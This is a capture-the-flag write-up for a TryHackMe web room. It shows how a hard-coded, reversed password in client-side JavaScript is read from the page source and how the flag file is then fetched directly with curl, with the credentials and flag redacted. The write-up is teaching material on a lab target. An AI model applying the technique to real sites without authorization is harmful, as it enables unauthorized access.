# TryHackMe - CyberHeroes (Web Security)

- **Room:** [CyberHeroes](https://tryhackme.com)
- **Category:** Web Security (Client-Side Authentication Bypass)
- **Difficulty:** Easy

---

## 📋 Scenario
The goal of this challenge is to bypass the authentication mechanism on the **CyberHeroes** login page (`login.html`) and retrieve the hidden flag.

---

## 🔍 Step-by-Step Walkthrough

### 1. Reconnaissance & Source Code Inspection
By inspecting the homepage (`index.html`), we discover a link to `login.html`. Using `curl` and `grep` from a Linux terminal, we inspect the client-side authentication script inside `login.html`:

```bash
curl -s http://<TARGET_IP>/login.html | grep -A 18 "function authenticate"
```

**Vulnerable JavaScript Code (values redacted):**
```javascript
function authenticate() {
  a = document.getElementById('uname')
  b = document.getElementById('pass')
  const RevereString = str => [...str].reverse().join('');
  if (a.value=="<redacted>" & b.value==RevereString("<redacted>")) {
    var xhttp = new XMLHttpRequest();
    xhttp.onreadystatechange = function() {
      if (this.readyState == 4 && this.status == 200) {
        document.getElementById("flag").innerHTML = this.responseText ;
        document.getElementById("todel").innerHTML = "";
        document.getElementById("rm").remove() ;
      }
    };
    xhttp.open("GET", "<long-random-path>_Flag_"+a.value+"_"+b.value+".txt", true);
    xhttp.send();
  }
  else {
    alert("Incorrect Password, try again.. you got this hacker !")
  }
}
```

### 2. Analyzing the Vulnerability
Authentication is handled entirely **client-side** in JavaScript:
* **Username (`a.value`):** hard-coded in the script (redacted).
* **Password (`b.value`):** a string reversed by a helper function, so it is readable by anyone who reverses it (redacted).
* **Flag Location:** Once authenticated, the script sends a `GET` request to a dynamically constructed `.txt` file containing both credentials in its filename.

### 3. Retrieving the Flag
We rebuild the exact target path in Bash and fetch the flag directly via `curl`:

```bash
USER="<redacted>"
PASS="<redacted>"
PATH_FILE="<long-random-path>_Flag_${USER}_${PASS}.txt"
curl -i "http://<TARGET_IP>/${PATH_FILE}"
```

**Flag:**
```text
flag{...} (redacted)
```

---

## 💡 Key Takeaways
- **Never rely on client-side authentication:** Any credential check written in front-end JavaScript is visible to anyone inspecting the page source.
- **Security by obscurity fails:** Reversing a password string (`RevereString`) or hiding a file behind a long random path does not protect sensitive data once the source code is exposed.
